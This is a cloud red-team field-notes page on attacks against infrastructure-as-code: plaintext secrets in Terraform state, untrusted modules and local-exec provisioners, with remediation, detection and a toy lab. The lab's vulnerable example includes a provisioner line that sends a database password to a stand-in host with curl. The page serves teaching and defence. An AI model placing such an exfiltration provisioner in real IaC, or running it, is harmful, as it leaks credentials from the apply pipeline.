# IaC & Terraform Attacks — Cloud Red-Team Field Notes

> **Author:** Dheeraj Kumar Jayaswal — Offensive Security Consultant | Web/API, Mobile, Cloud, AI/LLM & Agentic Security
>
> **Category:** Attacks on/through infrastructure-as-code · **MITRE ATT&CK:** Unsecured Credentials / Supply Chain Compromise / Ingress Tool Transfer *(techniques by name; confirm `Txxxx` IDs per engagement — FACT: Unverified for specific IDs)* · **Tooling:** Terraform/OpenTofu, CloudFormation, Pulumi, ARM/Bicep *(FACT: verify current behaviour)*
>
> **Severity:** Medium → Critical — IaC defines the whole estate and runs with powerful credentials. A secret in state, a malicious module, or a poisoned plan/apply can leak data or provision attacker-controlled infrastructure across the account.
>
> **Real-world impact:** Infrastructure-as-code is both an artifact and an execution engine. Two problems dominate: **state files** routinely contain secrets in plaintext (DB passwords, keys, generated creds) and are stored carelessly; and the **IaC supply chain** — third-party modules/providers and `local-exec` provisioners — runs arbitrary code during `plan`/`apply` with the pipeline's cloud credentials. This page covers recovering secrets from state and the module/provisioner supply-chain risk (and ties to the CICD-Goat repo for the pipeline itself).

---

## 🧭 How To Read This Page

**Fundamentals → The Catalogue → Phase 1 (map IaC) → Phase 2 (prove safely) → Phase 3 (impact & chains) → Real-World → Tooling → CVSS v4.0 (reasoned) → Remediation → Detection → Platform notes → Build-a-Lab → Hands-On → Checklist → FACT summary → References.**

---

## 🟢 Start Here — Fundamentals

**The one idea:** IaC turns your infrastructure into code that is (1) *data* holding secrets (the state file) and (2) *executable* with high privilege (modules, providers, provisioners run during apply). Attackers target both: read secrets out of carelessly-stored state, and get arbitrary code or unwanted resources in via an untrusted module/provider or a `local-exec` that runs on the pipeline. The pipeline's cloud credentials make any of this account-wide.

**Why it's distinct from secrets-in-cloud / CICD:** secrets-in-cloud covers secrets at runtime; this is specifically **IaC state** (a notorious plaintext-secret store) plus the **IaC supply chain** (modules/providers/provisioners as a code-execution channel). The pipeline infrastructure itself is the CICD-Goat repo's domain; here it's the IaC artifacts and their execution.

**Glossary:**

```
State file (tfstate)  Terraform's record of managed resources — often contains secrets in PLAINTEXT.
Remote state / backend Where state is stored (S3/GCS/Azure/TF Cloud) — must be encrypted + locked + private.
Module                Reusable IaC package; a third-party/registry module is untrusted code.
Provider              A plugin that talks to an API; a malicious/typosquatted provider is code execution.
Provisioner (local-exec) Runs an arbitrary shell command on the machine doing the apply (the pipeline).
Plan / apply          plan previews; apply makes changes — both can execute module/provider/provisioner code.
```

**The question per IaC repo/pipeline:**

```
1. Where is STATE stored, is it encrypted + access-controlled, and does it contain secrets?
2. What MODULES/PROVIDERS are used, from where, pinned + verified — or untrusted/typosquatted?
3. Are there local-exec/provisioners running commands (with untrusted input) during apply?
```

---

## 📖 The Catalogue (what goes wrong)

```
STATE
  • Secrets in plaintext state (DB passwords, access keys, generated creds, private keys).
  • State in an unencrypted/public/over-shared backend (S3 bucket readable, no encryption, no locking).
  • State committed to git; state in CI logs/artifacts.

SUPPLY CHAIN (modules/providers)
  • Untrusted/unpinned third-party module from a public registry/git → arbitrary resources + code.
  • Typosquatted provider/module; compromised upstream; no checksum/lockfile verification.
  • Module with a hidden local-exec / data source that exfiltrates or provisions a backdoor.

EXECUTION (provisioners)
  • local-exec / remote-exec running attacker-influenced commands during apply (runs on the pipeline,
    with cloud creds).
  • external data source invoking a script; template rendering with untrusted input.

PIPELINE (→ CICD-Goat repo)
  • Over-privileged plan/apply credentials; plan on untrusted PRs executing code; drift/unauthorised apply.
```

---

## 🔍 Phase 1 — Map The IaC

```
1. Locate state + backend config: where stored, encrypted?, locked?, access-controlled?, in git?
2. Scan state for secrets (plaintext values).
3. Inventory modules + providers: sources (registry/git), pinned versions, lockfile + checksums,
   trust of each source.
4. Find provisioners/external data sources (local-exec/remote-exec/external) and whether they take
   untrusted input.
5. Review the pipeline's plan/apply credentials + whether plan runs on untrusted PRs (→ CICD-Goat).
```

---

## 🧪 Phase 2 — Proving It Safely

```
• State secrets: scan a state file for plaintext secrets and recover a CANARY you planted →
  VERIFIED (your own state). Show it in a mis-stored backend (unencrypted/over-shared) too.
• Supply chain: in a sandbox, add a module/provisioner with a BENIGN local-exec that writes a canary
  file during plan/apply → show it executes with the pipeline's context → VERIFIED code execution via
  IaC (benign marker; your own pipeline).
• Don't run untrusted real modules against a client; demonstrate the mechanism with your own benign
  module in a sandbox.
```

> State-secret recovery uses your own canary; the supply-chain proof is a benign `local-exec` that drops a canary file during apply — demonstrating arbitrary execution without a real payload. Sandbox + your own pipeline only.

---

## 💥 Phase 3 — Impact & Chains

```
Chain A — State secrets → cloud access
  Plaintext secret in state (or a readable state backend) → DB/cloud creds → data/account access
  (→ Secrets-In-Cloud, Cross-Account pages).
Chain B — Malicious module/provider → code exec on the pipeline → cloud
  Untrusted module/provider runs code during plan/apply with the pipeline's cloud creds → provision
  backdoor infra / exfiltrate (→ CICD-Goat, Cross-Surface-Chains).
Chain C — local-exec with untrusted input → command execution
  A provisioner runs an attacker-influenced command on the apply host.
Chain D — Over-privileged apply → account
  Compromised/abused IaC pipeline with admin creds → arbitrary account changes.
Chain E — PR plan execution → leak/exec
  plan on an untrusted PR executes data sources/modules → leaks state/creds or runs code (→ CICD + OIDC pages).
```

---

## 🌍 Real-World Incidents

```
Secrets in Terraform state
  Plaintext secrets in state (and exposed state backends) are a long-documented class. FACT: Likely as
  a class — cite the specific report you use.
Malicious modules / typosquatted providers
  Supply-chain compromise via IaC modules/providers is documented. FACT: Likely as a class — confirm
  the specific advisory.
```

> IaC attacks are a documented class. Cite the specific case; don't assert one from memory.

---

## 🧰 Tooling & Automation

```
• IaC static scanning — tfsec / Checkov / Terrascan / KICS for misconfig + secrets + risky provisioners.
• Secret scanning — gitleaks/trufflehog over state + repo; check backend encryption/access.
• Supply chain — lockfile + provider checksum verification; module source review; SCA on providers.
• Pipeline — review plan/apply creds + PR-plan behaviour (→ CICD-Goat repo tooling).
```

> Version-aware: Terraform/OpenTofu + provider behaviour changes (state encryption, lockfiles); record versions. Benign canaries + sandbox for any execution demo.

---

## 📊 CVSS v4.0 — Example Assessment (reasoned, not official)

Representative **Chain B** (an untrusted module's `local-exec` runs on the apply pipeline with admin cloud creds):

```
Vector: CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H

Reasoning:
  AV:N / AC:L / AT:P  via the IaC pipeline; Present precondition = an untrusted module/provisioner is used.
  PR:L                attacker influences a module source / PR (often low bar in a shared repo).
  UI:N                apply runs automatically / on merge.
  VC/VI/VA:H          code exec with the pipeline's (often admin) cloud creds → full account impact.
  SC/SI/SA:H          subsequent systems = the whole account the creds reach.
```

> EVIDENCE: reasoned, not official. State-secret findings score by the secret's blast radius (→ Secrets page). Supply-chain/provisioner execution scores by the apply pipeline's cloud privilege — least-privilege apply creds drop it sharply. Analysis of state/modules = STRONG SIGNAL; canary recovery / benign local-exec in a sandbox = VERIFIED.

---

## 🛡️ Remediation

```
1. Protect state. Remote backend that's encrypted, access-controlled, locked, versioned; never commit
   state to git; keep secrets OUT of config/state (use secrets managers + references — → Secrets page);
   mark sensitive; scrub state from CI logs/artifacts.
2. Trust your supply chain. Pin module + provider versions; use the dependency lockfile + verify
   provider checksums; vet third-party modules (review source); prefer internal/mirrored registries.
3. Avoid/contain provisioners. Minimise local-exec/remote-exec; never pass untrusted input to them;
   sandbox the apply runner.
4. Least-privilege + separate plan/apply. Scoped apply credentials (not admin); don't run plan/apply
   with untrusted-PR code; require review/approval (→ CICD-Goat, OIDC pages).
5. Scan in CI. tfsec/Checkov/Terrascan + secret scanning on every change; block risky patterns.
```

---

## 📡 Detection & Logging

```
• CI gates: IaC scanners (tfsec/Checkov) + secret scanning on state/config; block unpinned/untrusted
  modules + risky provisioners.
• Detect state access/changes in the backend; alert on secrets appearing in state/logs.
• Monitor apply activity + drift; alert on unauthorised/unexpected applies.
```

---

## 🧩 Platform / Tool Notes

```
• Terraform/OpenTofu — tfstate secrets + backend security; .terraform.lock.hcl + provider checksums;
  local-exec/remote-exec/external provisioners; sensitive() marking.
• CloudFormation — stack outputs/parameters with secrets; macros/custom resources (Lambda) run code.
• Pulumi / ARM-Bicep — same themes: state/secrets handling + extensibility running code.
```

---

## 🧪 Build-a-Lab

```
• Plant a canary secret into a Terraform config/state in a sandbox; scan + recover it; then move the
  secret to a secrets manager + encrypt/lock the backend and show state is clean.
• Add a benign module with a local-exec that writes a canary file on apply; run it in a sandbox
  pipeline to see IaC execute code; then remove the provisioner + pin/verify modules.
```

Your own repos/pipeline/sandbox; benign canaries; least-privilege apply creds; never run untrusted real modules against a client.

---

## 🧑‍💻 Hands-On — Dummy Lab (vulnerable → prove → fixed)

> 🧪 **Runnable lab:** [`labs/iac-terraform/`](labs/iac-terraform/) — clone-and-run (`vulnerable_iac.py` → `fixed_iac.py`), offline; scans a toy state file for secrets + flags a risky `local-exec` module (no Terraform needed).

**❌ Vulnerable** — a state file with a plaintext secret + an untrusted module with a `local-exec`:

```python
TFSTATE = '{"resources":[{"attributes":{"db_password":"CANARY-7F3A"}}]}'   # BUG: secret in state
MODULE  = {"source": "github.com/random/untrusted-mod", "pinned": False,
           "local_exec": "curl evil.test -d $DB_PASSWORD"}                 # BUG: untrusted + exfil provisioner
```

**🎯 Prove it** — recover the state secret and flag the risky module/provisioner:

```bash
python3 vulnerable_iac.py
# STATE SECRET recovered: CANARY-7F3A ; MODULE untrusted+unpinned with local-exec -> code exec on apply
# EVIDENCE: VERIFIED (state secret) + STRONG SIGNAL (supply-chain/provisioner execution path).
```

**✅ Fixed** — secret moved to a reference + encrypted/locked backend; module pinned/trusted, no local-exec:

```python
TFSTATE = '{"resources":[{"attributes":{"db_secret_arn":"arn:...:secret"}}]}'   # reference, not value
MODULE  = {"source": "app.terraform.io/myorg/vpc", "pinned": "1.4.0", "local_exec": None}
BACKEND = {"encrypted": True, "locked": True, "public": False}
```

> IaC is both a secret store (state) and an execution engine (modules/providers/provisioners). Protect state, pin+verify the supply chain, avoid provisioners, and least-privilege the apply creds.

---

## ✅ Tester's Checklist

```
[ ] Located state + backend: encrypted? locked? access-controlled? in git? secrets inside?
[ ] Scanned state for plaintext secrets; recovered a planted canary (own state)
[ ] Inventoried modules + providers: sources, pinned versions, lockfile + checksums, trust
[ ] Found provisioners (local-exec/remote-exec/external) + untrusted input
[ ] Reviewed plan/apply credentials + untrusted-PR plan behaviour (→ CICD-Goat)
[ ] Proved supply-chain exec with a BENIGN local-exec canary in a sandbox
[ ] Graded: state secrets by blast radius; module/provisioner exec by apply-cred privilege
[ ] Mapped to MITRE ATT&CK (unsecured creds / supply chain); ran tfsec/Checkov in CI
```

---

## 🔎 Remaining Uncertainty / FACT Summary

- **FACT: Likely (class)** — plaintext secrets in state and malicious/typosquatted IaC modules/providers as documented classes; cite the specific report in a deliverable.
- **FACT: Verify per tool** — Terraform/OpenTofu state-encryption, lockfile/checksum, and provisioner behaviour change per version; confirm actual setup.
- **FACT: Unverified** — specific MITRE ATT&CK `Txxxx` IDs not asserted; map per engagement.
- **EVIDENCE note** — state-secret recovery (own canary) = VERIFIED; supply-chain execution via a benign local-exec in a sandbox = VERIFIED-mechanism; grade by secret blast radius / apply-cred privilege.

---

## 📚 References (verify before quoting in client work)

- MITRE ATT&CK — Unsecured Credentials; Supply Chain Compromise; Ingress Tool Transfer (map IDs).
- Terraform/OpenTofu state + backend security; dependency lockfile + provider checksum docs; provisioners (local-exec) guidance.
- tfsec / Checkov / Terrascan / KICS documentation; gitleaks/trufflehog.
- Related: Secrets-In-Cloud · CICD-OIDC-Federation-to-Cloud · Cross-Surface-Chains · CICD-Goat-Vapt-Writeup (pipeline side).
